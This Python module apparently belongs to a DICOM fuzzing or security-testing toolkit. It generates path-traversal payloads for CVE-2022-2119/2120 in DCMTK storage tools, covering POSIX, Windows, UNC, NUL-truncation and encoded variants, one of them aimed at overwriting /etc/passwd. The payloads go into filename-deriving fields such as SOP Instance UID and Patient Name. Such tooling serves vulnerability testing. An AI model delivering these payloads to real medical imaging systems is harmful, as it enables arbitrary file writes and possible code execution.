# SPDX-License-Identifier: GPL-2.0-only
from ._common import *

from ._injection import _injection_base_dataset, _payload_lookup

# =============================================================================
# Path Traversal Attacks - directory traversal in stored DICOM filenames
# =============================================================================

class PathTraversalAttacks:
    """
    Relative path traversal in the DICOM attributes that DCMTK tools use to
    build the names of the files they write to disk (CVE-2022-2119 /
    CVE-2022-2120, fixed in DCMTK 3.6.7).

    storescp / dcmrecv name each received object after DICOM attributes:

        received file   <- SOP Instance UID  (0008,0018)
        per-study dir   <- Study Instance UID (0020,000D)  with --sort-on-study-uid
        per-patient dir <- Patient Name      (0010,0010)  with --sort-on-patientname

    The SCU tools (movescu / getscu) write incoming C-MOVE / C-GET
    sub-operation results the same way. Before 3.6.7 these values were used
    unsanitised, so ``../`` (POSIX) or ``..\\`` (Windows) sequences let a
    peer write DICOM files outside the intended storage directory under a
    controlled name -- a write primitive that can escalate to RCE by landing
    a file in a startup / cron / web-root path.

    CVE-2022-2119 is the SCP side: deliver these with ``deliver.send_cstore``
    to a live storescp. CVE-2022-2120 is the SCU side: serve the same crafted
    dataset from ``c_scare.server.RawSCP`` to a connecting client. The
    payloads are identical -- only the delivery direction differs.

    Pure payload generators - no network I/O. ``metadata`` carries the
    matching sop_class_uid / sop_instance_uid for send_cstore.
    """

    # (id, traversal value, description) - directory-escape sequences left
    # unsanitised on the filename-deriving attributes.
    _TRAVERSAL_PAYLOADS = [
        ('posix',    '../../../../../../tmp/c-scare-traversal',
         'POSIX relative traversal'),
        ('posix_proof', '../../../../../../tmp/c-scare-traversal-proof',
         'POSIX relative traversal with an unambiguous proof canary'),
        ('etc_passwd', '../../../../../../etc/passwd',
         'POSIX relative traversal targeting /etc/passwd overwrite'),
        ('null_byte', '../../../../../../tmp/attacker-controlled.attacker\x00.DCM',
         'POSIX traversal with attacker-controlled extension before NUL truncation'),
        ('ui_pad_nul', '../../../../../../tmp/c-scare-ui-pad0',
         'odd-length UI traversal relying on DICOM NUL padding'),
        ('overlong_uid', '../../../../../../tmp/c-scare-' + ('A' * 80),
         'over-64-character UI traversal value'),
        ('vm_first', '../../../../../../tmp/c-scare-vm-first\\1.2.3.4.5',
         'VM separator with malicious first SOP Instance UID value'),
        ('vm_second', '1.2.3.4.5\\../../../../../../tmp/c-scare-vm-second',
         'VM separator with malicious second SOP Instance UID value'),
        ('windows',  '..\\..\\..\\..\\..\\..\\Windows\\Temp\\c-scare-traversal',
         'Windows relative traversal'),
        ('windows_absolute', 'C:\\Windows\\Temp\\c-scare-traversal',
         'Windows drive-absolute path escaping the storage root'),
        ('unc', '\\\\localhost\\share\\c-scare-traversal',
         'Windows UNC path escaping the storage root'),
        ('absolute', '/tmp/c-scare-traversal',
         'absolute path escaping the storage root'),
        ('mixed',    '..\\../..\\../..\\../c-scare-traversal',
         'mixed forward/back separators'),
        ('encoded',  '..%2f..%2f..%2f..%2fc-scare-traversal',
         'URL-encoded traversal sequence'),
    ]

    _MULTI_FIELD_PROOF_ROOT = '../../../../../../tmp/c-scare-traversal-proof'

    @classmethod
    def _lookup(cls, payload_id: str) -> Tuple[str, str]:
        """Return (traversal value, description) for a payload id."""
        return _payload_lookup(cls._TRAVERSAL_PAYLOADS, payload_id, 'traversal payload')

    @classmethod
    def sop_instance_uid_traversal(cls, payload_id: str = 'posix') -> AttackResult:
        """Path traversal in SOP Instance UID - drives the received file name."""
        value, note = cls._lookup(payload_id)
        ds = _injection_base_dataset()
        ds[0x00080018] = Element(0x0008, 0x0018, 'UI', value)
        return AttackResult(
            name=f'path_traversal_sop_uid_{payload_id}',
            category='path_traversal',
            payload=ds.encode(),
            description=f'SOP Instance UID carries a {note}',
            expected_behavior='storescp/SCU must sanitise path separators '
                              'before naming the received file',
            metadata={
                'cve': 'CVE-2022-2119',
                'cves': ['CVE-2022-2119', 'CVE-2022-2120'],
                'coverage_scope': 'dataset-and-command-sop-instance-uid',
                'target_field': '(0008,0018) SOP Instance UID',
                'traversal_payload': value,
                'regression_case': 'null-byte-extension-bypass'
                                   if payload_id == 'null_byte' else None,
                'dicom_ui_boundary': payload_id if payload_id in (
                    'null_byte', 'ui_pad_nul', 'overlong_uid') else None,
                'dicom_vm_boundary': payload_id if payload_id in (
                    'vm_first', 'vm_second') else None,
                'vm_separator': payload_id in ('vm_first', 'vm_second'),
                'null_byte_filename_truncation': payload_id in (
                    'null_byte', 'ui_pad_nul'),
                'overlong_uid': payload_id == 'overlong_uid',
                'attacker_controlled_extension': '.attacker'
                                                 if payload_id == 'null_byte'
                                                 else None,
                'extension_bypass': '.DCM suffix may be hidden behind embedded NUL'
                                    if payload_id in ('null_byte', 'ui_pad_nul')
                                    else None,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': value,
            },
        )

    @classmethod
    def command_sop_instance_uid_traversal(cls,
                                           payload_id: str = 'null_byte') -> AttackResult:
        """Path traversal in C-STORE command Affected SOP Instance UID only.

        Some receivers derive the stored filename from the DIMSE command set
        instead of the dataset value. This keeps the dataset SOP Instance UID
        benign while sending the malicious value as (0000,1000).
        """
        value, note = cls._lookup(payload_id)
        ds = _injection_base_dataset()
        return AttackResult(
            name=f'path_traversal_command_sop_uid_{payload_id}',
            category='path_traversal',
            payload=ds.encode(),
            description=f'C-STORE command Affected SOP Instance UID carries a {note}',
            expected_behavior='Receiver must sanitise the command SOP Instance UID '
                              'before naming the received file',
            metadata={
                'cve': 'CVE-2022-2119',
                'cves': ['CVE-2022-2119', 'CVE-2022-2120'],
                'coverage_scope': 'command-sop-instance-uid-only',
                'target_field': '(0000,1000) Affected SOP Instance UID',
                'dataset_sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
                'traversal_payload': value,
                'regression_case': 'null-byte-extension-bypass'
                                   if payload_id == 'null_byte' else None,
                'dicom_ui_boundary': payload_id if payload_id in (
                    'null_byte', 'ui_pad_nul', 'overlong_uid') else None,
                'dicom_vm_boundary': payload_id if payload_id in (
                    'vm_first', 'vm_second') else None,
                'vm_separator': payload_id in ('vm_first', 'vm_second'),
                'null_byte_filename_truncation': payload_id in (
                    'null_byte', 'ui_pad_nul'),
                'overlong_uid': payload_id == 'overlong_uid',
                'attacker_controlled_extension': '.attacker'
                                                 if payload_id == 'null_byte'
                                                 else None,
                'extension_bypass': '.DCM suffix may be hidden behind embedded NUL'
                                    if payload_id in ('null_byte', 'ui_pad_nul')
                                    else None,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': value,
            },
        )

    @classmethod
    def dataset_only_sop_instance_uid_traversal(
            cls, payload_id: str = 'null_byte') -> AttackResult:
        """Path traversal in dataset SOP Instance UID only.

        This keeps the DIMSE command Affected SOP Instance UID benign so a
        receiver that compares command-vs-dataset UIDs must reject or sanitise
        the dataset value before any filesystem write.
        """
        value, note = cls._lookup(payload_id)
        ds = _injection_base_dataset()
        ds[0x00080018] = Element(0x0008, 0x0018, 'UI', value)
        return AttackResult(
            name=f'path_traversal_dataset_only_sop_uid_{payload_id}',
            category='path_traversal',
            payload=ds.encode(),
            description=f'Dataset SOP Instance UID carries a {note} while the '
                        'C-STORE command UID stays benign',
            expected_behavior='Receiver must reject mismatched unsafe UIDs or '
                              'sanitise before naming the received file',
            metadata={
                'cve': 'CVE-2022-2119',
                'cves': ['CVE-2022-2119', 'CVE-2022-2120'],
                'coverage_scope': 'dataset-sop-instance-uid-only',
                'target_field': '(0008,0018) SOP Instance UID',
                'dataset_sop_instance_uid': value,
                'command_sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
                'traversal_payload': value,
                'regression_case': 'null-byte-extension-bypass'
                                   if payload_id == 'null_byte' else None,
                'dicom_ui_boundary': payload_id if payload_id in (
                    'null_byte', 'ui_pad_nul', 'overlong_uid') else None,
                'dicom_vm_boundary': payload_id if payload_id in (
                    'vm_first', 'vm_second') else None,
                'vm_separator': payload_id in ('vm_first', 'vm_second'),
                'null_byte_filename_truncation': payload_id in (
                    'null_byte', 'ui_pad_nul'),
                'overlong_uid': payload_id == 'overlong_uid',
                'attacker_controlled_extension': '.attacker'
                                                 if payload_id == 'null_byte'
                                                 else None,
                'extension_bypass': '.DCM suffix may be hidden behind embedded NUL'
                                    if payload_id in ('null_byte', 'ui_pad_nul')
                                    else None,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @classmethod
    def file_meta_sop_instance_uid_traversal(
            cls, payload_id: str = 'null_byte') -> AttackResult:
        """Path traversal in illegal-on-network File Meta SOP Instance UID.

        Network C-STORE datasets should not contain group 0002 file meta, but
        this probes receivers that accidentally parse (0002,0003) and use it
        for storage naming anyway.
        """
        value, note = cls._lookup(payload_id)
        ds = _injection_base_dataset()
        ds._force_append(Element(0x0002, 0x0003, 'UI', value))
        return AttackResult(
            name=f'path_traversal_file_meta_sop_uid_{payload_id}',
            category='path_traversal',
            payload=ds.encode(),
            description=f'File Meta Media Storage SOP Instance UID carries a {note}',
            expected_behavior='Receiver must ignore illegal network file meta or '
                              'sanitise before naming the received file',
            metadata={
                'cve': 'CVE-2022-2119',
                'cves': ['CVE-2022-2119', 'CVE-2022-2120'],
                'coverage_scope': 'file-meta-sop-instance-uid',
                # The group-0002 element inside the Data Set is the attack:
                # PS3.5 forbids it on the network, and the question is whether
                # a receiver parses it anyway and names a file from it.
                'bug_class': 'file-meta-element-in-dataset',
                'target_field': '(0002,0003) Media Storage SOP Instance UID',
                'dataset_sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
                'traversal_payload': value,
                'regression_case': 'null-byte-extension-bypass'
                                   if payload_id == 'null_byte' else None,
                'dicom_ui_boundary': payload_id if payload_id in (
                    'null_byte', 'ui_pad_nul', 'overlong_uid') else None,
                'dicom_vm_boundary': payload_id if payload_id in (
                    'vm_first', 'vm_second') else None,
                'vm_separator': payload_id in ('vm_first', 'vm_second'),
                'null_byte_filename_truncation': payload_id in (
                    'null_byte', 'ui_pad_nul'),
                'overlong_uid': payload_id == 'overlong_uid',
                'attacker_controlled_extension': '.attacker'
                                                 if payload_id == 'null_byte'
                                                 else None,
                'extension_bypass': '.DCM suffix may be hidden behind embedded NUL'
                                    if payload_id in ('null_byte', 'ui_pad_nul')
                                    else None,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @classmethod
    def study_instance_uid_traversal(cls, payload_id: str = 'posix') -> AttackResult:
        """Path traversal in Study Instance UID - drives the per-study dir.

        Reached when storescp runs with --sort-on-study-uid (-su).
        """
        value, note = cls._lookup(payload_id)
        ds = _injection_base_dataset()
        ds[0x0020000D] = Element(0x0020, 0x000D, 'UI', value)
        return AttackResult(
            name=f'path_traversal_study_uid_{payload_id}',
            category='path_traversal',
            payload=ds.encode(),
            description=f'Study Instance UID carries a {note}',
            expected_behavior='storescp must sanitise path separators before '
                              'naming the per-study subdirectory',
            metadata={
                'cve': 'CVE-2022-2119',
                'requires_option': '--sort-on-study-uid (-su)',
                'target_field': '(0020,000D) Study Instance UID',
                'traversal_payload': value,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @classmethod
    def patient_name_traversal(cls, payload_id: str = 'posix') -> AttackResult:
        """Path traversal in Patient Name - drives the per-patient dir.

        Reached when storescp runs with --sort-on-patientname (-sp).
        """
        value, note = cls._lookup(payload_id)
        ds = _injection_base_dataset()
        ds[0x00100010] = Element(0x0010, 0x0010, 'PN', value)
        return AttackResult(
            name=f'path_traversal_patient_name_{payload_id}',
            category='path_traversal',
            payload=ds.encode(),
            description=f'Patient Name carries a {note}',
            expected_behavior='storescp must sanitise path separators before '
                              'naming the per-patient subdirectory',
            metadata={
                'cve': 'CVE-2022-2119',
                'requires_option': '--sort-on-patientname (-sp)',
                'target_field': '(0010,0010) Patient Name',
                'traversal_payload': value,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @classmethod
    def multi_field_storage_path_probe(cls) -> AttackResult:
        """Put one proof canary across every common storage-naming field.

        This is a benign proof-of-impact payload: a vulnerable receiver may
        write a DICOM object or storage directory under the canary path, while a
        partially sanitising receiver often leaves the canary text inside its
        storage root. Either outcome is easy to distinguish from generic import
        noise and identify in DUT-side filesystem monitoring.
        """
        root = cls._MULTI_FIELD_PROOF_ROOT
        overrides = {
            'SOPInstanceUID': f'{root}/sop-instance',
            'StudyInstanceUID': f'{root}/study-instance',
            'SeriesInstanceUID': f'{root}/series-instance',
            'PatientName': f'{root}/patient-name',
            'PatientID': 'CSCARE-PATH-PROOF',
        }
        ds = _injection_base_dataset()
        ds[0x00080018] = Element(0x0008, 0x0018, 'UI', overrides['SOPInstanceUID'])
        ds[0x0020000D] = Element(0x0020, 0x000D, 'UI', overrides['StudyInstanceUID'])
        ds[0x0020000E] = Element(0x0020, 0x000E, 'UI', overrides['SeriesInstanceUID'])
        ds[0x00100010] = Element(0x0010, 0x0010, 'PN', overrides['PatientName'])
        ds[0x00100020] = Element(0x0010, 0x0020, 'LO', overrides['PatientID'])
        return AttackResult(
            name='path_traversal_multi_field_storage_probe',
            category='path_traversal',
            payload=ds.encode(),
            description='SOP, Study, Series, and Patient fields carry the same '
                        'path traversal proof canary',
            expected_behavior='Receiver must reject the object or prove every '
                              'storage path is canonicalised inside the intended '
                              'root before filesystem writes occur',
            metadata={
                'cve': 'CVE-2022-2119',
                'cves': ['CVE-2022-2119', 'CVE-2022-2120'],
                'coverage_scope': 'multi-field-storage-path-proof',
                'target_fields': [
                    '(0008,0018) SOP Instance UID',
                    '(0020,000D) Study Instance UID',
                    '(0020,000E) Series Instance UID',
                    '(0010,0010) Patient Name',
                    '(0010,0020) Patient ID',
                ],
                'traversal_payload': root,
                'proof_canary_leaf': 'c-scare-traversal-proof',
                'expected_escape_prefixes': [
                    '/tmp/c-scare-traversal-proof',
                    '/var/tmp/c-scare-traversal-proof',
                ],
                'sanitized_storage_marker': 'c-scare-traversal-proof',
                'cstore_field_overrides': overrides,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': overrides['SOPInstanceUID'],
            },
        )

    @classmethod
    def stage2_series_db_copy_and_cmove_symlink_traversal(cls) -> AttackResult:
        """Dual-stage SOPInstanceUID traversal for temp-dir scan + DB copy + C-MOVE symlink.

        In multi-stage storage SCPs, an incoming C-STORE object may be
        first written to ``mSeriesDirectory->path() + "/" + SOPInstanceUID + ".DCM"``,
        then scanned inside ``mSeriesDirectory`` on association close and copied
        by the storage database importer to
        ``std::filesystem::path(location) / (instanceUID + ".dcm")``, and later
        referenced during subsequent study retrieval.
        Includes a complete image Pixel module so both stages accept the instance.
        """
        value = './../../tmp/c-scare-stage2-copy'
        ds = _injection_base_dataset()
        ds[0x00080018] = Element(0x0008, 0x0018, 'UI', value)
        ds = ds / Element(0x0028, 0x0002, 'US', 1)
        ds = ds / Element(0x0028, 0x0004, 'CS', 'MONOCHROME2')
        ds = ds / Element(0x0028, 0x0010, 'US', 4)
        ds = ds / Element(0x0028, 0x0011, 'US', 4)
        ds = ds / Element(0x0028, 0x0100, 'US', 8)
        ds = ds / Element(0x0028, 0x0101, 'US', 8)
        ds = ds / Element(0x0028, 0x0102, 'US', 7)
        ds = ds / Element(0x0028, 0x0103, 'US', 0)
        ds = ds / Element.raw(0x7FE00010, b'OB', b'\x00' * 16)
        return AttackResult(
            name='path_traversal_stage2_series_db_copy_and_cmove_symlink',
            category='path_traversal',
            payload=ds.encode(),
            description='Complete image dataset with ./../../ SOPInstanceUID '
                        'probing handleCSTORE temp write, storeSeriesToDB '
                        'copy_file, and DicomRetrieve create_symlink',
            expected_behavior='Receiver must canonicalize SOPInstanceUID at '
                              'temp write, DB import copy, and C-MOVE retrieve',
            metadata={
                'cve': 'CVE-2022-2119',
                'cves': ['CVE-2022-2119', 'CVE-2022-2120'],
                'coverage_scope': 'stage2-db-copy-and-cmove-symlink',
                'target_field': '(0008,0018) SOP Instance UID',
                'traversal_payload': value,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': value,
            },
        )

    @classmethod
    def all(cls) -> Generator[AttackResult, None, None]:
        """Yield every path-traversal attack payload."""
        # SOP Instance UID always names the received file: full sweep.
        for pid, _value, _note in cls._TRAVERSAL_PAYLOADS:
            yield cls.sop_instance_uid_traversal(pid)
        yield cls.multi_field_storage_path_probe()
        yield cls.stage2_series_db_copy_and_cmove_symlink_traversal()
        # Filename source ambiguity: command-only, dataset-only, and illegal
        # file-meta variants for the highest-risk null-byte extension-bypass shape.
        yield cls.command_sop_instance_uid_traversal('null_byte')
        yield cls.dataset_only_sop_instance_uid_traversal('null_byte')
        yield cls.file_meta_sop_instance_uid_traversal('null_byte')
        # Study Instance UID names the per-study dir (needs -su).
        for pid in ('posix', 'windows', 'windows_absolute', 'absolute'):
            yield cls.study_instance_uid_traversal(pid)
        # Patient Name names the per-patient dir (needs -sp).
        for pid in ('posix', 'windows', 'windows_absolute', 'absolute'):
            yield cls.patient_name_traversal(pid)
